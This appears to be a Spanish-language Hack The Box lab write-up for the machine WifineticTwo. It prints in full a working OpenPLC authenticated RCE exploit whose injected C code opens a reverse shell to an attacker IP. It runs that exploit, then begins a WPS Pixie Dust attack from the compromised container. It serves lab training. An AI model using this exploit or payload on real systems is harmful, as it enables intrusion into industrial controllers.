![WifineticTwo](https://cdn.services-k8s.prod.aws.htb.systems/content/machines/avatar/9e4d90cd-2086-4756-b4ef-0ca5d487e230.png)

```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/WifineticTwo
╰─ >>  pyhtb machine start WifineticTwo
[*] Resolving name 'WifineticTwo'...
[*] Starting machine ID 593...
[+] Start request sent successfully!
[*] Waiting for machine to boot...
[+] Machine is online! IP: 10.129.3.167
```

```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/WifineticTwo
╰─ >>  rustscan -a 10.129.3.167 --no-banner --ulimit 3000 -r 1-65535 -- -A -sCV -o Ports.txt
[~] Automatically increasing ulimit value to 3000.
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open 10.129.3.167:22
Open 10.129.3.167:8080
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -A -sCV -o Ports.txt" on ip 10.129.3.167
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.93 ( https://nmap.org ) at 2026-11-29 18:47 CET
NSE: Loaded 155 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 18:47
Completed NSE at 18:47, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 18:47
Completed NSE at 18:47, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 18:47
Completed NSE at 18:47, 0.00s elapsed
Initiating Ping Scan at 18:47
Scanning 10.129.3.167 [4 ports]
Completed Ping Scan at 18:47, 0.36s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 18:47
Completed Parallel DNS resolution of 1 host. at 18:47, 0.17s elapsed
DNS resolution of 1 IPs took 0.17s. Mode: Async [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, CN: 0]
Initiating SYN Stealth Scan at 18:47
Scanning 10.129.3.167 [2 ports]
Discovered open port 8080/tcp on 10.129.3.167
Discovered open port 22/tcp on 10.129.3.167
Completed SYN Stealth Scan at 18:47, 0.38s elapsed (2 total ports)
Initiating Service scan at 18:47
Scanning 2 services on 10.129.3.167
Completed Service scan at 18:47, 35.27s elapsed (2 services on 1 host)
Initiating OS detection (try #1) against 10.129.3.167
Retrying OS detection (try #2) against 10.129.3.167
Initiating Traceroute at 18:48
Completed Traceroute at 18:48, 0.31s elapsed
Initiating Parallel DNS resolution of 2 hosts. at 18:48
Completed Parallel DNS resolution of 2 hosts. at 18:48, 0.05s elapsed
DNS resolution of 2 IPs took 0.06s. Mode: Async [#: 1, OK: 0, NX: 2, DR: 0, SF: 0, TR: 2, CN: 0]
NSE: Script scanning 10.129.3.167.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 18:48
Completed NSE at 18:48, 8.64s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 18:48
Completed NSE at 18:48, 0.62s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 18:48
Completed NSE at 18:48, 0.00s elapsed
Nmap scan report for 10.129.3.167
Host is up, received echo-reply ttl 63 (0.32s latency).
Scanned at 2026-11-29 18:47:21 CET for 52s

PORT     STATE SERVICE    REASON         VERSION
22/tcp   open  ssh        syn-ack ttl 63 OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 48add5b83a9fbcbef7e8201ef6bfdeae (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC82vTuN1hMqiqUfN+Lwih4g8rSJjaMjDQdhfdT8vEQ67urtQIyPszlNtkCDn6MNcBfibD/7Zz4r8lr1iNe/Afk6LJqTt3OWewzS2a1TpCrEbvoileYAl/Feya5PfbZ8mv77+MWEA+kT0pAw1xW9bpkhYCGkJQm9OYdcsEEg1i+kQ/ng3+GaFrGJjxqYaW1LXyXN1f7j9xG2f27rKEZoRO/9HOH9Y+5ru184QQXjW/ir+lEJ7xTwQA5U1GOW1m/AgpHIfI5j9aDfT/r4QMe+au+2yPotnOGBBJBz3ef+fQzj/Cq7OGRR96ZBfJ3i00B/Waw/RI19qd7+ybNXF/gBzptEYXujySQZSu92Dwi23itxJBolE6hpQ2uYVA8VBlF0KXESt3ZJVWSAsU3oguNCXtY7krjqPe6BZRy+lrbeska1bIGPZrqLEgptpKhz14UaOcH9/vpMYFdSKr24aMXvZBDK1GJg50yihZx8I9I367z0my8E89+TnjGFY2QTzxmbmU=
|   256 b7896c0b20ed49b2c1867c2992741c1f (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBH2y17GUe6keBxOcBGNkWsliFwTRwUtQB3NXEhTAFLziGDfCgBV7B9Hp6GQMPGQXqMk7nnveA8vUz0D7ug5n04A=
|   256 18cd9d08a621a8b8b6f79f8d405154fb (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKfXa+OM5/utlol5mJajysEsV4zb/L0BJ1lKxMPadPvR
8080/tcp open  http-proxy syn-ack ttl 63 Werkzeug/1.0.1 Python/2.7.18
| http-title: Site doesn't have a title (text/html; charset=utf-8).
|_Requested resource was http://10.129.3.167:8080/login
| fingerprint-strings:
|   FourOhFourRequest:
|     HTTP/1.0 404 NOT FOUND
|     content-type: text/html; charset=utf-8
|     content-length: 232
|     vary: Cookie
|     set-cookie: session=eyJfcGVybWFuZW50Ijp0cnVlfQ.awxlMw.qIqQkeLybj-aNqHb6TKw98Wukgg; Expires=Sun, 29-Nov-2026 17:52:31 GMT; HttpOnly; Path=/
|     server: Werkzeug/1.0.1 Python/2.7.18
|     date: Sun, 29 Nov 2026 17:47:31 GMT
|     <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
|     <title>404 Not Found</title>
|     <h1>Not Found</h1>
|     <p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>
|   GetRequest:
|     HTTP/1.0 302 FOUND
|     content-type: text/html; charset=utf-8
|     content-length: 219
|     location: http://0.0.0.0:8080/login
|     vary: Cookie
|     set-cookie: session=eyJfZnJlc2giOmZhbHNlLCJfcGVybWFuZW50Ijp0cnVlfQ.awxlMA.gilwge4F5pkDJqzCbAxeZB8TM_I; Expires=Sun, 29-Nov-2026 17:52:28 GMT; HttpOnly; Path=/
|     server: Werkzeug/1.0.1 Python/2.7.18
|     date: Sun, 29 Nov 2026 17:47:28 GMT
|     <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
|     <title>Redirecting...</title>
|     <h1>Redirecting...</h1>
|     <p>You should be redirected automatically to target URL: <a href="/login">/login</a>. If not click the link.
|   HTTPOptions:
|     HTTP/1.0 200 OK
|     content-type: text/html; charset=utf-8
|     allow: HEAD, OPTIONS, GET
|     vary: Cookie
|     set-cookie: session=eyJfcGVybWFuZW50Ijp0cnVlfQ.awxlMQ.pxMTzNIKgH_VsFwaGTASwwtE0aA; Expires=Sun, 29-Nov-2026 17:52:29 GMT; HttpOnly; Path=/
|     content-length: 0
|     server: Werkzeug/1.0.1 Python/2.7.18
|     date: Sun, 29 Nov 2026 17:47:29 GMT
|   RTSPRequest:
|     HTTP/1.1 400 Bad request
|     content-length: 90
|     cache-control: no-cache
|     content-type: text/html
|     connection: close
|     <html><body><h1>400 Bad request</h1>
|     Your browser sent an invalid request.
|_    </body></html>
|_http-server-header: Werkzeug/1.0.1 Python/2.7.18
| http-methods:
|_  Supported Methods: HEAD OPTIONS GET
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port8080-TCP:V=7.93%I=7%D=11/29%Time=6B0C6531%P=x86_64-pc-linux-gnu%r(G
SF:etRequest,24C,"HTTP/1\.0\x20302\x20FOUND\r\ncontent-type:\x20text/html;
SF:\x20charset=utf-8\r\ncontent-length:\x20219\r\nlocation:\x20http://0\.0
SF:\.0\.0:8080/login\r\nvary:\x20Cookie\r\nset-cookie:\x20session=eyJfZnJl
SF:c2giOmZhbHNlLCJfcGVybWFuZW50Ijp0cnVlfQ\.awxlMA\.gilwge4F5pkDJqzCbAxeZB8
SF:TM_I;\x20Expires=Sun,\x2029-Nov-2026\x2017:52:28\x20GMT;\x20HttpOnly;\x
SF:20Path=/\r\nserver:\x20Werkzeug/1\.0\.1\x20Python/2\.7\.18\r\ndate:\x20
SF:Sun,\x2029\x20Nov\x202026\x2017:47:28\x20GMT\r\n\r\n<!DOCTYPE\x20HTML\x
SF:20PUBLIC\x20\"-//W3C//DTD\x20HTML\x203\.2\x20Final//EN\">\n<title>Redir
SF:ecting\.\.\.</title>\n<h1>Redirecting\.\.\.</h1>\n<p>You\x20should\x20b
SF:e\x20redirected\x20automatically\x20to\x20target\x20URL:\x20<a\x20href=
SF:\"/login\">/login</a>\.\x20\x20If\x20not\x20click\x20the\x20link\.")%r(
SF:HTTPOptions,14E,"HTTP/1\.0\x20200\x20OK\r\ncontent-type:\x20text/html;\
SF:x20charset=utf-8\r\nallow:\x20HEAD,\x20OPTIONS,\x20GET\r\nvary:\x20Cook
SF:ie\r\nset-cookie:\x20session=eyJfcGVybWFuZW50Ijp0cnVlfQ\.awxlMQ\.pxMTzN
SF:IKgH_VsFwaGTASwwtE0aA;\x20Expires=Sun,\x2029-Nov-2026\x2017:52:29\x20GM
SF:T;\x20HttpOnly;\x20Path=/\r\ncontent-length:\x200\r\nserver:\x20Werkzeu
SF:g/1\.0\.1\x20Python/2\.7\.18\r\ndate:\x20Sun,\x2029\x20Nov\x202026\x201
SF:7:47:29\x20GMT\r\n\r\n")%r(RTSPRequest,CF,"HTTP/1\.1\x20400\x20Bad\x20r
SF:equest\r\ncontent-length:\x2090\r\ncache-control:\x20no-cache\r\nconten
SF:t-type:\x20text/html\r\nconnection:\x20close\r\n\r\n<html><body><h1>400
SF:\x20Bad\x20request</h1>\nYour\x20browser\x20sent\x20an\x20invalid\x20re
SF:quest\.\n</body></html>\n")%r(FourOhFourRequest,224,"HTTP/1\.0\x20404\x
SF:20NOT\x20FOUND\r\ncontent-type:\x20text/html;\x20charset=utf-8\r\nconte
SF:nt-length:\x20232\r\nvary:\x20Cookie\r\nset-cookie:\x20session=eyJfcGVy
SF:bWFuZW50Ijp0cnVlfQ\.awxlMw\.qIqQkeLybj-aNqHb6TKw98Wukgg;\x20Expires=Sun
SF:,\x2029-Nov-2026\x2017:52:31\x20GMT;\x20HttpOnly;\x20Path=/\r\nserver:\
SF:x20Werkzeug/1\.0\.1\x20Python/2\.7\.18\r\ndate:\x20Sun,\x2029\x20Nov\x2
SF:02026\x2017:47:31\x20GMT\r\n\r\n<!DOCTYPE\x20HTML\x20PUBLIC\x20\"-//W3C
SF://DTD\x20HTML\x203\.2\x20Final//EN\">\n<title>404\x20Not\x20Found</titl
SF:e>\n<h1>Not\x20Found</h1>\n<p>The\x20requested\x20URL\x20was\x20not\x20
SF:found\x20on\x20the\x20server\.\x20If\x20you\x20entered\x20the\x20URL\x2
SF:0manually\x20please\x20check\x20your\x20spelling\x20and\x20try\x20again
SF:\.</p>\n");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Linux 4.15 - 5.6 (95%), Linux 5.0 (95%), Linux 5.0 - 5.4 (95%), Linux 5.3 - 5.4 (95%), Linux 2.6.32 (95%), Linux 5.0 - 5.3 (94%), Linux 3.1 (94%), Linux 3.2 (94%), AXIS 210A or 211 Network Camera (Linux 2.6.17) (94%), Linux 5.4 (94%)
No exact OS matches for host (test conditions non-ideal).
TCP/IP fingerprint:
SCAN(V=7.93%E=4%D=11/29%OT=22%CT=%CU=40249%PV=Y%DS=2%DC=T%G=N%TM=6B0C655D%P=x86_64-pc-linux-gnu)
SEQ(SP=106%GCD=1%ISR=10E%TI=Z%CI=Z%II=I%TS=A)
OPS(O1=M552ST11NW7%O2=M552ST11NW7%O3=M552NNT11NW7%O4=M552ST11NW7%O5=M552ST11NW7%O6=M552ST11)
WIN(W1=FE88%W2=FE88%W3=FE88%W4=FE88%W5=FE88%W6=FE88)
ECN(R=Y%DF=Y%T=40%W=FAF0%O=M552NNSNW7%CC=Y%Q=)
T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)
T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)
T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)
U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)
IE(R=Y%DFI=N%T=40%CD=S)

Uptime guess: 36.959 days (since Fri Oct 23 20:46:56 2026)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=262 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 8080/tcp)
HOP RTT       ADDRESS
1   302.38 ms 10.10.14.1
2   302.51 ms 10.129.3.167

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 18:48
Completed NSE at 18:48, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 18:48
Completed NSE at 18:48, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 18:48
Completed NSE at 18:48, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 53.38 seconds
           Raw packets sent: 66 (4.596KB) | Rcvd: 40 (3.056KB)
```

Viendo que tenemos el puerto `8080` abierto con un servicio web, vamos a ver de que se trata.

<img width="2524" height="1082" alt="imagen" src="https://github.com/user-attachments/assets/c8a12f31-fd45-4ea4-9597-75b39fa3d2af" />

Se trata de un OpenPLC. Este es la interfaz web integrada que permite administrar, monitorear y ejecutar programas de PLC desde un navegador. 
Revisando el siguiente post: https://openplc.discussion.community/post/cannot-login-with-login-password-11874352, podemos ver que las contraseñas por defecto son las siguientes.
```
openplc / openplc
```

Tras probarlas, vemos que funcionan y podemos acceder al portal.

<img width="2516" height="1274" alt="imagen" src="https://github.com/user-attachments/assets/ddfb5559-1938-42ff-bb30-f7ef24872830" />

Tras buscar en internet, vemos que existe el `CVE-2021-47770` que permite la ejecución remota de comandos en el sistema y la oportunidad de ganar acceso a el.
Exploit: https://www.exploit-db.com/exploits/49803

>[!info] Para que el exploit funcione, he realizado los siguientes cambios:
>- Cambié el archivo que se compila de 681871.st a blank_program.st .
>- Quité las dos cookies de sesión pegadas en el código. Las peticiones a /upload-program y /hardware ahora reutilizan la sesión autenticada de requests.Session() .
>- Añadí mensajes con el código HTTP y la URL de las etapas de subida, activación, hardware, compilación, dashboard e inicio del PLC.
>- Añadí una muestra del final de la respuesta de compilación para que se puedan ver errores aunque el servidor devuelva HTTP 200.
>- Cambié return 0; por return; en la función C, que está declarada como void.
>- Corregí el mensaje final: HTTP 200 de /start_plc no prueba que se haya recibido una shell; un 504 tampoco permite saberlo sin revisar el listener.
> 
> ```python
> # Exploit Title: OpenPLC 3 - Remote Code Execution (Authenticated)
> # Date: 25/04/2021
> # Exploit Author: Fellipe Oliveira
> # Vendor Homepage: https://www.openplcproject.com/
> # Software Link: https://github.com/thiagoralves/OpenPLC_v3
> # Version: OpenPLC v3
> # Tested on: Ubuntu 16.04,Debian 9,Debian 10 Buster
>
> #/usr/bin/python3
>
> import requests
> import sys
> import time
> import optparse
> import re
>
> parser = optparse.OptionParser()
> parser.add_option('-u', '--url', action="store", dest="url", help="Base target uri (ex. http://target-uri:8080)")
> parser.add_option('-l', '--user', action="store", dest="user", help="User credential to login")
> parser.add_option('-p', '--passw', action="store", dest="passw", help="Pass credential to login")
> parser.add_option('-i', '--rip', action="store", dest="rip", help="IP for Reverse Connection")
> parser.add_option('-r', '--rport', action="store", dest="rport", help="Port for Reverse Connection")
>
> options, args = parser.parse_args()
> if not options.url:
>     print('[+] Remote Code Execution on OpenPLC_v3 WebServer')
>     print('[+] Specify an url target')
>     print("[+] Example usage: exploit.py -u http://target-uri:8080 -l admin -p admin -i 192.168.1.54 -r 4444")
>     exit()
>
> host = options.url
> login = options.url + '/login'
> upload_program = options.url + '/programs'
> compile_program = options.url + '/compile-program?file=blank_program.st'
> run_plc_server = options.url + '/start_plc'
> user = options.user
> password = options.passw
> rev_ip = options.rip
> rev_port = options.rport
> x = requests.Session()
>
> def auth():
>     print('[+] Remote Code Execution on OpenPLC_v3 WebServer')
>     time.sleep(1)
>     print('[+] Checking if host '+host+' is Up...')
>     host_up = x.get(host)
>     try:
>         if host_up.status_code == 200:
>             print('[+] Host Up! ...')
>     except:
>         print('[+] This host seems to be down :( ')
>         sys.exit(0)
>
>     print('[+] Trying to authenticate with credentials '+user+':'+password+'')
>     time.sleep(1)
>     submit = {
>         'username': user,
>         'password': password
>     }
>     x.post(login, data=submit)
>     response = x.get(upload_program)
>
>     if len(response.text) > 30000 and response.status_code == 200:
>         print('[+] Login success!')
>         time.sleep(1)
>     else:
>         print('[x] Login failed :(')
>         sys.exit(0)
>
> def injection():
>     print('[+] PLC program uploading... ')
>     upload_url = host + "/upload-program"
>     upload_headers = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:78.0) Gecko/20100101 Firefox/78.0", "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8", "Accept-Language": "en-US,en;q=0.5", "Accept-Encoding": "gzip, deflate", "Content-Type": "multipart/form-data; boundary=---------------------------210749863411176965311768214500", "Origin": host, "Connection": "close", "Referer": host + "/programs", "Upgrade-Insecure-Requests": "1"}
>     upload_data = "-----------------------------210749863411176965311768214500\r\nContent-Disposition: form-data; name=\"file\"; filename=\"program.st\"\r\nContent-Type: application/vnd.sailingtracker.track\r\n\r\nPROGRAM prog0\n  VAR\n    var_in : BOOL;\n    var_out : BOOL;\n  END_VAR\n\n  var_out := var_in;\nEND_PROGRAM\n\n\nCONFIGURATION Config0\n\n  RESOURCE Res0 ON PLC\n    TASK Main(INTERVAL := T#50ms,PRIORITY := 0);\n    PROGRAM Inst0 WITH Main : prog0;\n  END_RESOURCE\nEND_CONFIGURATION\n\r\n-----------------------------210749863411176965311768214500\r\nContent-Disposition: form-data; name=\"submit\"\r\n\r\nUpload Program\r\n-----------------------------210749863411176965311768214500--\r\n"
>     upload = x.post(upload_url, headers=upload_headers, data=upload_data)
>     print(f"[i] /upload-program: HTTP {upload.status_code} {upload.url}")
>
>     act_url = host + "/upload-program-action"
>     act_headers = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:78.0) Gecko/20100101 Firefox/78.0", "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8", "Accept-Language": "en-US,en;q=0.5", "Accept-Encoding": "gzip, deflate", "Content-Type": "multipart/form-data; boundary=---------------------------374516738927889180582770224000", "Origin": host, "Connection": "close", "Referer": host + "/upload-program", "Upgrade-Insecure-Requests": "1"}
>     act_data = "-----------------------------374516738927889180582770224000\r\nContent-Disposition: form-data; name=\"prog_name\"\r\n\r\nprogram.st\r\n-----------------------------374516738927889180582770224000\r\nContent-Disposition: form-data; name=\"prog_descr\"\r\n\r\n\r\n-----------------------------374516738927889180582770224000\r\nContent-Disposition: form-data; name=\"prog_file\"\r\n\r\n681871.st\r\n-----------------------------374516738927889180582770224000\r\nContent-Disposition: form-data; name=\"epoch_time\"\r\n\r\n1617682656\r\n-----------------------------374516738927889180582770224000--\r\n"
>     upload_act = x.post(act_url, headers=act_headers, data=act_data)
>     print(f"[i] /upload-program-action: HTTP {upload_act.status_code} {upload_act.url}")
>     time.sleep(2)
>
> def connection():
>     print('[+] Attempt to Code injection...')
>     inject_url = host + "/hardware"
>     inject_dash = host + "/dashboard"
>     inject_headers = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:78.0) Gecko/20100101 Firefox/78.0", "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8", "Accept-Language": "en-US,en;q=0.5", "Accept-Encoding": "gzip, deflate", "Content-Type": "multipart/form-data; boundary=---------------------------289530314119386812901408558722", "Origin": host, "Connection": "close", "Referer": host + "/hardware", "Upgrade-Insecure-Requests": "1"}
>     inject_data = "-----------------------------289530314119386812901408558722\r\nContent-Disposition: form-data; name=\"hardware_layer\"\r\n\r\nblank_linux\r\n-----------------------------289530314119386812901408558722\r\nContent-Disposition: form-data; name=\"custom_layer_code\"\r\n\r\n#include \"ladder.h\"\r\n#include <stdio.h>\r\n#include <sys/socket.h>\r\n#include <sys/types.h>\r\n#include <stdlib.h>\r\n#include <unistd.h>\r\n#include <netinet/in.h>\r\n#include <arpa/inet.h>\r\n\r\n\r\n//-----------------------------------------------------------------------------\r\n\r\n//-----------------------------------------------------------------------------\r\nint ignored_bool_inputs[] = {-1};\r\nint ignored_bool_outputs[] = {-1};\r\nint ignored_int_inputs[] = {-1};\r\nint ignored_int_outputs[] = {-1};\r\n\r\n//-----------------------------------------------------------------------------\r\n\r\n//-----------------------------------------------------------------------------\r\nvoid initCustomLayer()\r\n{\r\n   \r\n    \r\n    \r\n}\r\n\r\n\r\nvoid updateCustomIn()\r\n{\r\n\r\n}\r\n\r\n\r\nvoid updateCustomOut()\r\n{\r\n    int port = "+rev_port+";\r\n    struct sockaddr_in revsockaddr;\r\n\r\n    int sockt = socket(AF_INET, SOCK_STREAM, 0);\r\n    revsockaddr.sin_family = AF_INET;       \r\n    revsockaddr.sin_port = htons(port);\r\n    revsockaddr.sin_addr.s_addr = inet_addr(\""+rev_ip+"\");\r\n\r\n    connect(sockt, (struct sockaddr *) &revsockaddr, \r\n    sizeof(revsockaddr));\r\n    dup2(sockt, 0);\r\n    dup2(sockt, 1);\r\n    dup2(sockt, 2);\r\n\r\n    char * const argv[] = {\"/bin/sh\", NULL};\r\n    execve(\"/bin/sh\", argv, NULL);\r\n\r\n    return;  \r\n    \r\n}\r\n\r\n\r\n\r\n\r\n\r\n\r\n-----------------------------289530314119386812901408558722--\r\n"
>     inject = x.post(inject_url, headers=inject_headers, data=inject_data)
>     print(f"[i] /hardware: HTTP {inject.status_code} {inject.url}")
>     time.sleep(3)
>     comp = x.get(compile_program)
>     print(f"[i] /compile-program: HTTP {comp.status_code} {comp.url}")
>     print("[i] Compilation response:", comp.text[-1000:].replace("\n", " "))
>     time.sleep(6)
>     dash = x.get(inject_dash)
>     print(f"[i] /dashboard: HTTP {dash.status_code} {dash.url}")
>     time.sleep(3)
>     print('[+] Spawning Reverse Shell...')
>     start = x.get(run_plc_server)
>     time.sleep(1)
>     print(f"[i] /start_plc: HTTP {start.status_code} {start.url}")
>     if start.status_code == 200:
>         print('[+] PLC start endpoint returned HTTP 200; check your listener for the shell.')
>         sys.exit(0)
>     else:
>         print('[!] /start_plc timed out or returned an error; check the listener first. The shell can connect even when this HTTP request returns 504.')
>         sys.exit(0)
>
> auth()
> injection()
> connection()
> ```

A continuación, lanzamos el RCE.
```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/WifineticTwo
╰─ >>  python3 rce.py -u http://10.129.3.167:8080 -l openplc -p openplc -i 10.10.14.73 -r 9001
[+] Remote Code Execution on OpenPLC_v3 WebServer
[+] Checking if host http://10.129.3.167:8080 is Up...
[+] Host Up! ...
[+] Trying to authenticate with credentials openplc:openplc
[+] Login success!
[+] PLC program uploading...
[i] /upload-program: HTTP 200 http://10.129.3.167:8080/upload-program
[i] /upload-program-action: HTTP 200 http://10.129.3.167:8080/upload-program-action
[+] Attempt to Code injection...
[i] /hardware: HTTP 200 http://10.129.3.167:8080/hardware
[i] /compile-program: HTTP 200 http://10.129.3.167:8080/compile-program?file=blank_program.st
[i] Compilation response:                  dashboard_button = document.getElementById('dashboard_button');                                  //If 'OK'                 if (req.status == 200)                 {                     //Update textarea text                     compilation_logs.value = req.responseText;                     if ((req.responseText.search("Compilation finished with errors!") != -1) || (req.responseText.search("Compilation finished successfully!") != -1))                     {                         dashboard_button.style.background='#E02222'                         dashboard_button.style.pointerEvents='auto'                     }                                          //Start a new update timer                     timeoutID = setTimeout('loadData()', 1000);                 }                 else                 {                     compilation_logs.value = 'There was a problem retrieving the logs. Error: ' + req.statusText;                 }             }         }     </script> </html>
[i] /dashboard: HTTP 200 http://10.129.3.167:8080/dashboard
[+] Spawning Reverse Shell...
```

```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/WifineticTwo
╰─ >>  penelope -i tun0 -p 9001
[+] Listening for reverse shells on 10.10.14.73:9001
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] Got reverse shell from attica01~10.129.3.167-Linux-x86_64 😍️ Assigned SessionID <1>
[+] Attempting to upgrade shell to PTY...
[+] Shell upgraded successfully using /usr/bin/python3! 💪
[+] Interacting with session [1], Shell Type: PTY, Menu key: F12
[+] Logging to /root/.penelope/sessions/attica01~10.129.3.167-Linux-x86_64/2026_11_29-19_09_35-732.log 📜
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
root@attica01:/opt/PLC/OpenPLC_v3/webserver#
```

Una vez aquí, hay que buscar la forma de escapar del contenedor. Para ello, vamos a revisar los puertos internos:
```sh
root@attica01:/opt/PLC/OpenPLC_v3/webserver$ ss -ltun
Netid                State                 Recv-Q                Send-Q                                Local Address:Port                                Peer Address:Port                Process
udp                  UNCONN                0                     0                                     127.0.0.53%lo:53                                       0.0.0.0:*
udp                  UNCONN                0                     0                                    10.0.3.52%eth0:68                                       0.0.0.0:*
tcp                  LISTEN                2                     5                                         127.0.0.1:43628                                    0.0.0.0:*
tcp                  LISTEN                0                     128                                         0.0.0.0:8080                                     0.0.0.0:*
tcp                  LISTEN                0                     4096                                  127.0.0.53%lo:53                                       0.0.0.0:*
```

Vemos que el puerto interno `68` pertenece a un cliente DHCP. La máquina lo usa para recibir la configuración de red del servidor DHCP, que normalmente escucha en UDP 67. Es normal verlo asociado a eth0.
```sh
root@attica01:/home$ ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host
       valid_lft forever preferred_lft forever
2: eth0@if18: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default qlen 1000
    link/ether 00:16:3e:fc:91:0c brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 10.0.3.2/24 brd 10.0.3.255 scope global eth0
       valid_lft forever preferred_lft forever
    inet 10.0.3.52/24 metric 100 brd 10.0.3.255 scope global secondary dynamic eth0
       valid_lft 2991sec preferred_lft 2991sec
    inet6 fe80::216:3eff:fefc:910c/64 scope link
       valid_lft forever preferred_lft forever
5: wlan0: <NO-CARRIER,BROADCAST,MULTICAST,UP> mtu 1500 qdisc mq state DOWN group default qlen 1000
    link/ether 02:00:00:00:02:00 brd ff:ff:ff:ff:ff:ff
```

Vemos que hay otra interfaz de red, una llamada `wlan0`, como si hubiera una antena conectada. Vamos a enumerar esta interfaz.
```sh
root@attica01:/home$ iw dev wlan0 scan | grep -E 'BSS |SSID:|WPS:|Wi-Fi Protected Setup State|Config methods'
BSS 02:00:00:00:01:00(on wlan0)
        SSID: plcrouter
        WPS:     * Version: 1.0
                 * Wi-Fi Protected Setup State: 2 (Configured)
                 * Config methods: Label, Display, Keypad
```

Vemos que hay un SSID llamado `plcrouter`, que está configurado con un `WPS 1.0`. Esto puede ser suceptible a un ataque llamado `Pixie Dust attack.`
>[!info] 
>Pixie Dust es un ataque contra WPS, el mecanismo que permite conectar dispositivos a una red Wi-Fi usando un PIN. Algunos puntos de acceso generan valores aleatorios débiles durante el intercambio WPS. Si ocurre, el atacante puede capturar ese intercambio y probar los PIN posibles fuera de línea, sin ir probando cada uno contra el router. Si recupera el PIN, puede obtener la clave WPA de la red.

Para llevar a cabo el ataque debemos descargar la herramienta llamada `OneShot` (https://raw.githubusercontent.com/fulvius31/OneShot/master/oneshot.py). A continuación, hay que conseguir el `BSSID` de la interfaz.
```sh
root@attica01:/tmp$ iw dev wlan0 scan
BSS 02:00:00:00:01:00(on wlan0)
        last seen: 3228.756s [boottime]
        TSF: 1795977587472692 usec (20786d, 18:39:47)
        freq: 2412
        beacon interval: 100 TUs
        capability: ESS Privacy ShortSlotTime (0x0411)
        signal: -30.00 dBm
        last seen: 0 ms ago
        Information elements from Probe Response frame:
        SSID: plcrouter
        Supported rates: 1.0* 2.0* 5.5* 11.0* 6.0 9.0 12.0 18.0
        DS Parameter set: channel 1
        ERP: Barker_Preamble_Mode
        Extended supported rates: 24.0 36.0 48.0 54.0
        RSN:     * Version: 1
                 * Group cipher: CCMP
                 * Pairwise ciphers: CCMP
                 * Authentication suites: PSK
                 * Capabilities: 1-PTKSA-RC 1-GTKSA-RC (0x0000)
        Supported operating classes:
                 * current operating class: 81
        Extended capabilities:
                 * Extended Channel Switching
                 * SSID List
                 * Operating Mode Notification
        WPS:     * Version: 1.0
                 * Wi-Fi Protected Setup State: 2 (Configured)
                 * Response Type: 3 (AP)
